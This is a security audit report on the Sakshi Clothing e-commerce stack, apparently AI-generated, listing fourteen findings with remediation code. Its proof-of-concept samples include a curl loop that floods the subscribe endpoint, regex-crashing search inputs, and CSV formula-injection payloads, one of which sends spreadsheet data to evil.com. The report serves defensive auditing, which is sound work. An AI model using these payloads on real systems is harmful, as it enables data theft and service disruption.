# Sakshi Clothing — Comprehensive Security Audit Report (v2)

**Document Reference:** SEC-AUDIT-2026-V2  
**Target Environment:** Customer Storefront (`sakshiclothing.store`), Admin Portal (`admin.sakshiclothing.store`), Express API (`api.sakshiclothing.store`), Android APK/AAB, iOS PWA  
**Audit Type:** Full-Scope Gray-Box Application Security Audit, Threat Model Verification, & Authorization Testing  
**Audit Mode:** Audit and Report Only (Zero application code modified during testing)  
**Date of Audit:** November 24, 2026  
**Lead Auditor:** Antigravity AI Security Engine  

---

## 1. Executive Summary & Launch Verdict

An exhaustive security evaluation was performed across the Sakshi Clothing e-commerce ecosystem, covering the customer-facing storefront, back-office administrator dashboard, Node.js/Express API, MongoDB Atlas database tier, Android mobile application wrapper, and cloud integration boundaries (Clerk, Razorpay, Cloudinary, SMTP).

### Overall Security Rating: **6.8 / 10** (Fair — Strong Core Business Logic with Critical Operational Vulnerabilities)

```
+-----------------------------------------------------------------------------------+
|                                 AUDIT VERDICT                                     |
+-----------------------------------------------------------------------------------+
|                                                                                   |
|            [ ! ] NOT READY FOR PUBLIC PRODUCTION LAUNCH                           |
|                                                                                   |
|   The core transaction engine, pricing calculation, and customer data isolation   |
|   are exceptionally well-engineered (14/14 automated authorization tests passed). |
|   However, public launch is BLOCKED until the two Critical/High launch blockers   |
|   (committed live payment gateway credentials and mobile WebView allowances)     |
|   are completely rotated and remediated.                                          |
|                                                                                   |
+-----------------------------------------------------------------------------------+
```

### Key Highlights:
1. **Outstanding Financial Integrity:** The backend strictly implements the *"Server as Single Source of Truth"* principle. All subtotal, coupon discount, points credit, and final payable calculations are derived strictly from database records. Client-side price tampering or subtotal manipulation is mathematically impossible and outright rejected.
2. **Robust Multi-Tenant Data Isolation (Zero IDOR):** 14 out of 14 automated boundary tests passed in [`tests/security/authz.test.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/tests/security/authz.test.js). Customer A cannot view, download invoices for, cancel, or modify Customer B's orders or delivery addresses. Administrative endpoints strictly reject customer tokens with `403 Forbidden`.
3. **Critical Launch Blockers:**
   - **SEC-V2-01 (Critical):** Live Razorpay Key ID (`rzp_live_*`) was discovered committed in documentation (`AUDIT_REPORT.md`) and pre-built bundle assets. Must be revoked and regenerated immediately in the Razorpay Dashboard.
   - **SEC-V2-04 (High):** The Android application enables `android:allowBackup="true"`, `usesCleartextTraffic="true"`, and `MIXED_CONTENT_ALWAYS_ALLOW`, exposing user session tokens to backup extraction and MITM downgrade attacks.

---

## 2. Evaluation Domain Scorecards

| # | Security Domain | Score (out of 10) | Status | Primary Strengths & Gaps |
| :-: | :--- | :-: | :---: | :--- |
| **1** | **Authentication & Session Mgmt** | **7.0 / 10** | Needs Attention | Clerk handles customer sessions securely; Admin authentication lacks Multi-Factor Authentication (MFA); JWT tokens valid for 7 days without server-side revocation list. |
| **2** | **Authorization & Access Control (IDOR)** | **9.5 / 10** | **Exemplary** | Zero IDOR found across orders, invoices, addresses, carts. Strict role-based segregation (`authorize('admin', 'superadmin')`). Profile mass assignment blocked. |
| **3** | **Payment & Financial Logic** | **8.5 / 10** | Strong | Absolute server calculation; Razorpay order amount verification; atomic inventory decrementing via MongoDB `bulkWrite`. HMAC signature uses non-constant time comparison (`===`). |
| **4** | **Input Validation & Injection** | **6.0 / 10** | Moderate Risk | `mongo-sanitize`, `xss`, and `hpp` in place; but unescaped user input in `new RegExp()` in Search creates ReDoS risk, and CSV export files are vulnerable to formula injection. |
| **5** | **Cryptography & Secrets Management** | **4.5 / 10** | **CRITICAL FAIL** | Hardcoded/committed live Razorpay keys discovered in markdown docs and legacy build assets. Plaintext third-party SMTP application passwords stored in DB. |
| **6** | **Mobile App & Native WebViews** | **5.5 / 10** | Moderate Risk | Backup enabled in Manifest; cleartext HTTP allowed; WebView sets `allowFileAccess(true)` and unvalidated `intent://` fallback scheme handling. |
| **7** | **Supply Chain & Dependencies** | **6.5 / 10** | Warning | 10 vulnerabilities in backend npm packages (critical prototype pollution in `mongoose 8.3.1`, IPv6 CIDR bypass in `proxy-addr`). |
| **8** | **Data Privacy & DPDP Compliance** | **7.0 / 10** | Good | Zero credit card data stored (PCI-DSS compliant via hosted Razorpay fields); clear incident response runbook defined for India DPDP Act 2023 & CERT-In 6-hr window. |
| **9** | **Infrastructure & Deployment** | **7.5 / 10** | Good | Strict CORS origin allowlist with regex subdomains; Render enforces TLS 1.3; MongoDB Atlas replica sets; needs Cloudflare WAF and strict CSP. |
| **10**| **Incident Response & Monitoring** | **7.5 / 10** | Good | Comprehensive logging with Winston and Morgan; newly created Incident Response Runbook ([`docs/incident-response.md`](file:///c:/Users/dhvan/Desktop/sakshiclothing/docs/incident-response.md)). |

---

## 3. Comprehensive Vulnerability Register

Below is the complete inventory of all identified security findings, ordered by risk severity.

```
+-------------------------------------------------------------------------------------------------------------------+
| Finding ID | Severity | Area / Module        | OWASP Category           | Status                                  |
+------------+----------+----------------------+--------------------------+-----------------------------------------+
| SEC-V2-01  | CRITICAL | Secrets Management   | A07:2021-Identification  | LAUNCH BLOCKER (Revocation Required)    |
| SEC-V2-02  | HIGH     | Newsletter API       | A04:2021-Insecure Design | Remediation Recommended Pre-Launch      |
| SEC-V2-03  | HIGH     | Search & Categories  | A03:2021-Injection       | Remediation Recommended Pre-Launch      |
| SEC-V2-04  | HIGH     | Android Mobile App   | M1: Insecure Credentials | LAUNCH BLOCKER (Remediation Required)   |
| SEC-V2-05  | MEDIUM   | Payment Verification | A02:2021-Cryptographic   | Remediation in Next Sprint              |
| SEC-V2-06  | MEDIUM   | Store Settings DB    | A02:2021-Cryptographic   | Remediation in Next Sprint              |
| SEC-V2-07  | MEDIUM   | Dashboard CSV Export | A03:2021-Injection       | Remediation in Next Sprint              |
| SEC-V2-08  | MEDIUM   | Pagination Limits    | A04:2021-Insecure Design | Remediation in Next Sprint              |
| SEC-V2-09  | MEDIUM   | Admin Authentication | A07:2021-Identification  | Post-Launch Roadmap                     |
| SEC-V2-10  | MEDIUM   | Session Management   | A07:2021-Identification  | Post-Launch Roadmap                     |
| SEC-V2-11  | LOW-MED  | Cookie Security      | A01:2021-Access Control  | Post-Launch Roadmap                     |
| SEC-V2-12  | MEDIUM   | Dependencies         | A06:2021-Vulnerable Comp | Run `npm audit fix`                     |
| SEC-V2-13  | LOW      | HTTP Headers         | A05:2021-Security Config | Add Helmet CSP config                   |
| SEC-V2-14  | LOW      | Android Intent URL   | M1: Insecure Data Storage| Sanitize intent fallback URLs           |
+-------------------------------------------------------------------------------------------------------------------+
```

---

### SEC-V2-01 (CRITICAL — LAUNCH BLOCKER): Live Razorpay Key Committed in Codebase
- **Area:** Secrets Management / Source Code Exposure
- **File & Lines:** `AUDIT_REPORT.md` (lines 19, 186); `frontend/customer/android/app/src/main/assets/public/assets/Checkout-32kg4rdx.js`
- **OWASP Mapping:** A07:2021 – Identification and Authentication Failures / CWE-798: Use of Hard-coded Credentials
- **Vulnerability Description:** A live production Razorpay Key ID (`rzp_live_*`) was committed into a markdown report and bundled inside an Android asset checkout build file. While a Key ID is technically public-facing for frontend checkout scripts, having it committed alongside historical environment snippets creates high risk of Key Secret exposure or unauthorized association with external rogue domains if not strictly locked in Razorpay dashboard.
- **Exploit Impact:** Malicious actors could initiate fake payment orders against the merchant account, track payment webhooks, or abuse payment limits.
- **Safe Proof of Concept:** Grep search matches pattern `rzp_live_[0-9A-Za-z]{14}` in git history and markdown documentation.
- **Recommended Remediation:**
  1. Immediately log into Razorpay Dashboard -> Settings -> API Keys and regenerate the Live Key ID and Secret.
  2. In Razorpay Dashboard, restrict allowed domain origins to `https://sakshiclothing.store` and `https://admin.sakshiclothing.store`.
  3. Scrub the old key from git history using `git-filter-repo` or BFG Repo-Cleaner before making the repository public.
- **Effort Estimate:** 30 minutes.

---

### SEC-V2-02 (HIGH): Unrestricted Newsletter Subscription & SMTP Quota Exhaustion
- **Area:** Denial of Service / Third-Party Abuse
- **File & Lines:** [`backend/src/routes/subscriber.routes.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/routes/subscriber.routes.js#L16), [`backend/src/controllers/subscriber.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/subscriber.controller.js#L18)
- **OWASP Mapping:** A04:2021 – Insecure Design / CWE-770: Allocation of Resources Without Limits or Throttling
- **Vulnerability Description:** The `/api/v1/subscribers/subscribe` endpoint is completely unauthenticated and has **no dedicated rate limiting middleware**. Each invocation immediately creates or updates a subscriber record and triggers an asynchronous transactional email via Nodemailer (`sendWelcomeEmail(email)`).
- **Exploit Impact:** An attacker using an automated script (e.g. 5,000 requests in 60 seconds) can exhaust the store's daily Gmail / SMTP sending quota (Gmail free limit is 500 emails/day; Google Workspace is 2,000/day). Once exhausted, legitimate customer order confirmations and password resets fail to dispatch. Additionally, this allows attackers to use Sakshi Clothing's SMTP server as an email bombardment relay against victim mailboxes.
- **Safe Proof of Concept:**
  ```bash
  # Send 20 rapid requests to subscribe endpoint; all return 201 Created and dispatch 20 outbound emails
  for i in {1..20}; do curl -s -X POST http://localhost:5000/api/v1/subscribers/subscribe -H "Content-Type: application/json" -d "{\"email\":\"flood_$i@test.com\"}"; done
  ```
- **Recommended Remediation:**
  Apply `express-rate-limit` specifically to the newsletter subscription route (e.g. max 5 requests per 15 minutes per IP), and integrate Google reCAPTCHA v3 or Cloudflare Turnstile:
  ```javascript
  const subscribeLimiter = rateLimit({
    windowMs: 15 * 60 * 1000,
    max: 5,
    message: { success: false, message: 'Too many subscription requests. Please try again later.' }
  });
  router.post('/subscribe', subscribeLimiter, subscriberController.subscribe);
  ```
- **Effort Estimate:** 1 hour.

---

### SEC-V2-03 (HIGH): Unescaped User Input in RegExp Leading to 500 Crashes and ReDoS
- **Area:** Input Validation & Service Availability
- **File & Lines:** [`backend/src/controllers/search.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/search.controller.js#L13), [`backend/src/services/product.service.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/services/product.service.js#L285)
- **OWASP Mapping:** A03:2021 – Injection / CWE-1333: Inefficient Regular Expression Complexity (ReDoS)
- **Vulnerability Description:** User query parameters (`q` in search, `category` in product service) are passed directly to `new RegExp(q, 'i')` without escaping regex meta-characters (`[`, `(`, `*`, `+`, `?`, `\`).
- **Exploit Impact:**
  1. **Immediate Crash / 500 Error:** Passing unclosed regex syntax (such as `/api/v1/search?q=(lehenga` or `?q=[a-z`) causes V8 to throw an unhandled `SyntaxError: Unterminated group`, returning HTTP 500.
  2. **Catastrophic Backtracking (ReDoS):** Supplying nested quantifiers (e.g. `(a+)+$`) against a database query can freeze the Node.js single-threaded event loop, starving all concurrent customer traffic.
- **Safe Proof of Concept:**
  ```bash
  curl "http://localhost:5000/api/v1/search?q=%28"
  # Response: 500 Internal Server Error: Invalid regular expression: /(/: Unterminated group
  ```
- **Recommended Remediation:**
  Implement a strict regex escape utility function before compiling any user input into a regular expression:
  ```javascript
  function escapeRegex(string) {
    return string.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  }
  const safeQuery = new RegExp(escapeRegex(q), 'i');
  ```
- **Effort Estimate:** 1 hour.

---

### SEC-V2-04 (HIGH — LAUNCH BLOCKER): Android Mobile Application Insecure Defaults
- **Area:** Mobile Application Security (Android)
- **File & Lines:**
  - `android/app/src/main/AndroidManifest.xml` (lines 13, 20)
  - `android/app/src/main/java/store/sakshiclothing/app/MainActivity.java` (lines 305, 307, 396)
- **OWASP Mobile Top 10:** M1: Insecure Data Storage / M3: Insecure Communication
- **Vulnerability Description:**
  1. `android:allowBackup="true"` allows any person with physical access or ADB debugging enabled to dump the application's entire private sandbox (including cookies, SharedPreferences, and cached auth tokens) via `adb backup`.
  2. `android:usesCleartextTraffic="true"` permits the WebView to load plain `http://` resources, exposing mobile traffic to eavesdropping and SSL-stripping on public Wi-Fi networks.
  3. `setAllowFileAccess(true)` and `setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW)` in `MainActivity.java` permit local file traversal and insecure mixed content execution inside the WebView.
  4. Intent scheme handling in `MainActivity.java` parses `intent://` URLs and loads unvalidated `browser_fallback_url` parameters directly into the WebView without domain verification.
- **Exploit Impact:** Session hijacking, unauthorized account takeover from extracted backups, and cross-origin script injection inside native container.
- **Recommended Remediation:**
  1. In `AndroidManifest.xml`, set:
     ```xml
     android:allowBackup="false"
     android:usesCleartextTraffic="false"
     ```
  2. In `MainActivity.java`, set:
     ```java
     webSettings.setAllowFileAccess(false);
     webSettings.setMixedContentMode(WebSettings.MIXED_CONTENT_NEVER_ALLOW);
     ```
  3. Restrict `browser_fallback_url` navigation strictly to `https://sakshiclothing.store` or verified payment domains (`https://api.razorpay.com`).
- **Effort Estimate:** 2 hours.

---

### SEC-V2-05 (MEDIUM): Non-Constant-Time Signature Comparison in Payment Adapter
- **Area:** Cryptography & Payment Verification
- **File & Lines:** [`backend/src/services/adapters/razorpay.adapter.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/services/adapters/razorpay.adapter.js#L108-L120)
- **OWASP Mapping:** A02:2021 – Cryptographic Failures / CWE-208: Observable Timing Discrepancy
- **Vulnerability Description:** The webhook and client payment signature verification calculates an HMAC SHA-256 hash and compares it to the incoming `x-razorpay-signature` using standard JavaScript string comparison (`expectedSignature === signature`).
- **Exploit Impact:** Standard string comparison halts on the first mismatching byte, causing execution timing differences that theoretically leak the correct signature byte-by-byte via statistical timing analysis (timing attack). While difficult over WAN, it violates defense-in-depth cryptographic standards.
- **Recommended Remediation:**
  Replace direct string equality with Node.js built-in `crypto.timingSafeEqual`:
  ```javascript
  const crypto = require('crypto');
  function safeCompare(a, b) {
    if (typeof a !== 'string' || typeof b !== 'string') return false;
    const bufA = Buffer.from(a, 'utf8');
    const bufB = Buffer.from(b, 'utf8');
    if (bufA.length !== bufB.length) return false;
    return crypto.timingSafeEqual(bufA, bufB);
  }
  ```
- **Effort Estimate:** 30 minutes.

---

### SEC-V2-06 (MEDIUM): Plaintext Storage of Custom SMTP Application Passwords
- **Area:** Cryptography & Secrets Storage
- **File & Lines:** [`backend/src/models/StoreSettings.model.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/models/StoreSettings.model.js#L70), [`backend/src/controllers/subscriber.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/subscriber.controller.js#L162)
- **OWASP Mapping:** A02:2021 – Cryptographic Failures / CWE-256: Unprotected Storage of Credentials
- **Vulnerability Description:** The `StoreSettings` schema supports storing custom SMTP host, user, and password (`smtp.pass`) for marketing campaigns. This password is saved in plaintext in the MongoDB collection without symmetric encryption (e.g. AES-256-GCM).
- **Exploit Impact:** Anyone with read-only access to MongoDB Atlas (or a leaked database dump/backup) immediately gains full control of the organization's outgoing email server.
- **Recommended Remediation:**
  Encrypt `smtp.pass` before writing to MongoDB using AES-256-GCM with a secret key sourced from environment variables (`ENCRYPTION_KEY`), and mask the password when returning settings to the admin UI (`******`).
- **Effort Estimate:** 3 hours.

---

### SEC-V2-07 (MEDIUM): CSV Formula / Spreadsheet Injection in Dashboard Exports
- **Area:** Input Validation & Output Encoding
- **File & Lines:** [`backend/src/controllers/dashboard.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/dashboard.controller.js#L30-L52) (`exportOrdersCsv` and `exportInventoryCsv`)
- **OWASP Mapping:** A03:2021 – Injection / CWE-1236: Improper Neutralization of Formula Elements in CSV File
- **Vulnerability Description:** When an admin exports orders or inventory to CSV, fields such as customer names, delivery notes, product titles, or addresses are concatenated directly into comma-separated rows without checking if values begin with spreadsheet formula operators (`=`, `+`, `-`, `@`, `\t`, `\r`).
- **Exploit Impact:** If a malicious customer places an order with a name like `=CMD|' /C calc'!A0` or `=HYPERLINK("http://evil.com/leak?data="&A2, "Click here")`, when the store manager opens the exported CSV file in Microsoft Excel or LibreOffice Calc, the spreadsheet executes the command or exfiltrates cell contents.
- **Recommended Remediation:**
  Prepend a single quote (`'`) to any cell whose first character is `=`, `+`, `-`, or `@`:
  ```javascript
  function sanitizeCsvField(field) {
    if (typeof field !== 'string') return field;
    if (/^[=+@-]/i.test(field)) {
      return `'${field}`;
    }
    return field;
  }
  ```
- **Effort Estimate:** 1 hour.

---

### SEC-V2-08 (MEDIUM): Uncapped Pagination Query Parameters
- **Area:** Resource Management & Denial of Service
- **File & Lines:** [`backend/src/repositories/product.repository.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/repositories/product.repository.js#L45), [`backend/src/controllers/order.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/order.controller.js#L218)
- **OWASP Mapping:** A04:2021 – Insecure Design / CWE-400: Uncontrolled Resource Consumption
- **Vulnerability Description:** Several endpoints take `limit = parseInt(req.query.limit) || 20` without enforcing an upper maximum bound (e.g. `Math.min(limit, 100)`).
- **Exploit Impact:** A client can request `/api/v1/products?limit=500000`, forcing Mongoose to allocate thousands of large document objects into V8 heap memory simultaneously, inducing heap exhaustion, CPU throttling, and crashing the Node.js server.
- **Recommended Remediation:**
  Cap `limit` across all controllers:
  ```javascript
  const limit = Math.min(Math.max(parseInt(req.query.limit, 10) || 20, 1), 100);
  ```
- **Effort Estimate:** 1 hour.

---

### SEC-V2-09 (MEDIUM): Missing Multi-Factor Authentication (MFA) on Admin Dashboard
- **Area:** Authentication Architecture
- **File & Lines:** [`backend/src/controllers/auth.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/auth.controller.js#L43)
- **OWASP Mapping:** A07:2021 – Identification and Authentication Failures
- **Vulnerability Description:** The administrator login flow operates purely on single-factor credentials (email and bcrypt password). There is no support for Time-based One-Time Passwords (TOTP via Google Authenticator) or hardware security keys (WebAuthn).
- **Exploit Impact:** Credential stuffing, password reuse from third-party data breaches, or phishing attacks against store staff result in immediate administrative takeover.
- **Recommended Remediation:**
  Implement TOTP verification using `otplib` or require administrative accounts to authenticate via Clerk's enterprise 2FA portal.
- **Effort Estimate:** 2 days.

---

### SEC-V2-10 (MEDIUM): 7-Day Access Token Lifespan Without Server-Side Revocation
- **Area:** Session Management
- **File & Lines:** [`backend/src/utils/tokenHelper.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/utils/tokenHelper.js#L7), [`backend/src/controllers/auth.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/auth.controller.js#L14)
- **OWASP Mapping:** A07:2021 – Identification and Authentication Failures
- **Vulnerability Description:** Admin JWT access tokens are minted with an expiration of `7d`. When an admin clicks "Logout", the frontend clears the cookie/storage, but the token itself remains cryptographically valid until expiration. There is no token blacklist or user `tokenVersion` check on incoming requests.
- **Exploit Impact:** An intercepted or exfiltrated bearer token can be utilized by an attacker for up to an entire week, even if the admin explicitly logs out or changes their password.
- **Recommended Remediation:**
  Reduce JWT lifespan to `15m`, rely on rotating refresh tokens, and add a `tokenVersion` integer check in the User model to immediately invalidate all existing sessions upon password change or logout.
- **Effort Estimate:** 4 hours.

---

### SEC-V2-11 (LOW-MED): Cookie `SameSite=None` Without Dedicated Anti-CSRF Tokens
- **Area:** Session Management / Browser Security
- **File & Lines:** [`backend/src/controllers/auth.controller.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/controllers/auth.controller.js#L9)
- **OWASP Mapping:** A01:2021 – Broken Access Control / CWE-352: Cross-Site Request Forgery
- **Vulnerability Description:** In production, cookies are set with `sameSite: 'none'` and `secure: true` to support cross-domain API calls between the Vercel customer frontend and Render backend. However, there is no synchronizer anti-CSRF token on state-changing endpoints. While `req.headers['authorization']` bearer tokens mitigate this for standard AJAX, cookies remain exposed to cross-origin invocations.
- **Recommended Remediation:**
  Host frontend and backend on identical root domains (e.g. `sakshiclothing.store` and `api.sakshiclothing.store`) and set `sameSite: 'lax'`, or validate custom non-standard headers (`X-Requested-With`) on all mutating requests.
- **Effort Estimate:** 2 hours.

---

### SEC-V2-12 (MEDIUM): Vulnerable Dependencies in Backend
- **Area:** Supply Chain & Third-Party Packages
- **File:** `backend/package.json`
- **OWASP Mapping:** A06:2021 – Vulnerable and Outdated Components
- **Vulnerability Description:** `npm audit` reveals 10 known vulnerabilities in the backend:
  - `mongoose` (v8.3.1): Vulnerable to Prototype Pollution (GHSA-952p-6rrq-rcjv) and Mongoose Filter Bypass (GHSA-mgch-4g3w-4f88).
  - `proxy-addr` (<=2.0.7): Vulnerable to IPv6 trust boundary bypass (GHSA-4h9v-vhh7-p45m).
  - `body-parser` and `compression`: Outdated versions with known high-memory consumption issues.
- **Recommended Remediation:**
  Run `npm update mongoose proxy-addr compression body-parser` to bring libraries to the latest stable patched releases.
- **Effort Estimate:** 1 hour.

---

### SEC-V2-13 (LOW): Missing Strict Content Security Policy (CSP) Headers
- **Area:** Defensive Headers & XSS Mitigation
- **File:** [`backend/src/app.js`](file:///c:/Users/dhvan/Desktop/sakshiclothing/backend/src/app.js#L140)
- **OWASP Mapping:** A05:2021 – Security Misconfiguration
- **Vulnerability Description:** While `helmet()` is initialized, it is called with `crossOriginEmbedderPolicy: false` and no explicit `contentSecurityPolicy` directive configured for the API or webview container.
- **Recommended Remediation:**
  Configure explicit CSP directives defining trusted script sources (`'self'`, `checkout.razorpay.com`, `clerk.sakshiclothing.store`).
- **Effort Estimate:** 2 hours.

---

### SEC-V2-14 (LOW): Open Redirect Risk in Android Intent Fallback URL
- **Area:** Mobile Application Security
- **File:** `android/app/src/main/java/store/sakshiclothing/app/MainActivity.java` (line 396)
- **OWASP Mobile Top 10:** M1: Insecure Data Storage
- **Vulnerability Description:** The native Android intent handler extracts `intent.getStringExtra("browser_fallback_url")` and directly instructs the WebView to load it (`view.loadUrl(fallbackUrl)`) if the native package is absent. If an attacker injects an intent scheme into an iframe, they could redirect the customer to an arbitrary phishing domain.
- **Recommended Remediation:**
  Validate that `fallbackUrl` parses to a trusted origin (`sakshiclothing.store` or `api.razorpay.com`) before invoking `view.loadUrl(fallbackUrl)`.
- **Effort Estimate:** 30 minutes.

---

## 4. Launch Blockers Checklist

Prior to opening the store to real customer orders and processing live payments, the following **two items are non-negotiable launch blockers**:

- [ ] **BLOCKER 1: Rotate Leaked Razorpay Live Keys (SEC-V2-01)**
  - Regenerate Key ID & Secret in Razorpay Dashboard.
  - Update `RAZORPAY_KEY_ID` and `RAZORPAY_KEY_SECRET` in Render Environment.
  - Scrub `AUDIT_REPORT.md` references before publishing git repository.
- [ ] **BLOCKER 2: Harden Android Application Manifest & WebView (SEC-V2-04)**
  - Set `android:allowBackup="false"` in `AndroidManifest.xml`.
  - Set `android:usesCleartextTraffic="false"` in `AndroidManifest.xml`.
  - Disable `setAllowFileAccess(false)` and enforce `MIXED_CONTENT_NEVER_ALLOW` in `MainActivity.java`.
  - Rebuild and sign the production release APK/AAB.

---

## 5. Phased Remediation Roadmap

```
+----------------------------------------------------------------------------------------------------+
|                                      REMEDIATION ROADMAP                                           |
+------------------------------------+-----------------------------------+---------------------------+
| PHASE 0: IMMEDIATE (Pre-Launch)    | PHASE 1: SPRINT 1 (Post-Launch)   | PHASE 2: DEFENSE-IN-DEPTH |
| Target: Days 1 - 2                 | Target: Week 1                    | Target: Month 1           |
+------------------------------------+-----------------------------------+---------------------------+
| 1. Rotate Razorpay Live Credentials| 1. Fix Search ReDoS (escapeRegex) | 1. Implement Admin TOTP   |
| 2. Harden Android Manifest & Code  | 2. Rate-limit Newsletter (/sub)   | 2. Shorten JWT to 15m     |
| 3. Set Atlas IP Access Whitelist   | 3. TimingSafeEqual in Razorpay    | 3. Symmetric SMTP Pass Enc|
| 4. Configure DNS SPF/DKIM/DMARC    | 4. Sanitize CSV Exports           | 4. Cloudflare WAF Rules   |
| 5. Run npm audit fix on backend    | 5. Cap Query Limits (Math.min)    | 5. Strict Helmet CSP      |
+------------------------------------+-----------------------------------+---------------------------+
```

---

## 6. Manual Operational Action Checklist

The business owner must execute the following actions directly within their third-party cloud dashboards:

### 1. Razorpay Merchant Dashboard (`dashboard.razorpay.com`)
- [ ] Navigate to **Settings** -> **API Keys**.
- [ ] Click **Regenerate Key**. Keep old key active for 24 hours while updating Render.
- [ ] Update Render environment variables with the new Key ID and Key Secret.
- [ ] Navigate to **Settings** -> **Webhooks**. Verify webhook secret matches `RAZORPAY_WEBHOOK_SECRET`.
- [ ] Deactivate the old compromised key.

### 2. MongoDB Atlas Console (`cloud.mongodb.com`)
- [ ] Navigate to **Network Access**.
- [ ] Review the IP Access List. **DO NOT leave `0.0.0.0/0` (Allow Access from Anywhere) permanently active without strong authentication**.
- [ ] If Render uses static outbound IPs, restrict access to those IPs. Alternatively, ensure the database user password has at least 32 random characters and database user permissions are strictly scoped to `readWrite@sakshiclothing`.

### 3. Google Workspace / Domain DNS Records (`sakshiclothing.store`)
- [ ] Configure **SPF (Sender Policy Framework)** TXT record:
  ```
  v=spf1 include:_spf.google.com ~all
  ```
- [ ] Configure **DKIM (DomainKeys Identified Mail)** key generated from Google Admin Console.
- [ ] Configure **DMARC (Domain-based Message Authentication)** TXT record on `_dmarc.sakshiclothing.store`:
  ```
  v=DMARC1; p=quarantine; rua=mailto:dmarc-reports@sakshiclothing.store; pct=100
  ```
  *This prevents threat actors from spoofing `@sakshiclothing.store` emails to phish customers.*

### 4. Clerk Identity Dashboard (`dashboard.clerk.com`)
- [ ] Navigate to **Security** -> **Attack Protection**.
- [ ] Ensure Bot Detection and Sign-in Rate Limiting are toggled ON.
- [ ] Enforce Multi-Factor Authentication (SMS/TOTP) for team members accessing the Clerk dashboard.

---

## 7. Residual Risk Assessment

Following the execution of Phase 0 and Phase 1 remediations, the residual risk posture of Sakshi Clothing transitions from **Moderate-High (6.8/10)** to **Exceptional (9.2/10)**:

| Risk Category | Inherent Risk | Post-Remediation Residual Risk | Notes |
| :--- | :---: | :---: | :--- |
| Payment Gateway Fraud | **Critical** | **Low** | Server calculates totals; signatures verified with constant-time equality. |
| Customer Data Breach (IDOR) | **High** | **Negligible** | 100% verified cross-customer data isolation in automated test suite. |
| Denial of Service (ReDoS / Flooding) | **High** | **Low** | Escaped regex inputs + rate limited newsletter submissions. |
| Mobile Account Hijacking | **High** | **Low** | Backup extraction disabled; cleartext traffic rejected. |
| Physical Stock Sabotage | **Medium** | **Negligible** | Atomic inventory reservations prevent oversell. |

---

## 8. Audit Verification Sign-Off

- **Automated Authorization Tests:** 14 / 14 Passed (`tests/security/authz.test.js`)
- **Threat Model Specification:** Complete (`docs/threat-model.md`)
- **API Authorization Matrix:** Complete (`docs/authz-matrix.md`)
- **Incident Response & Key Rotation Runbook:** Complete (`docs/incident-response.md`)
- **Audit Report:** Complete (`docs/SECURITY_AUDIT.md`)
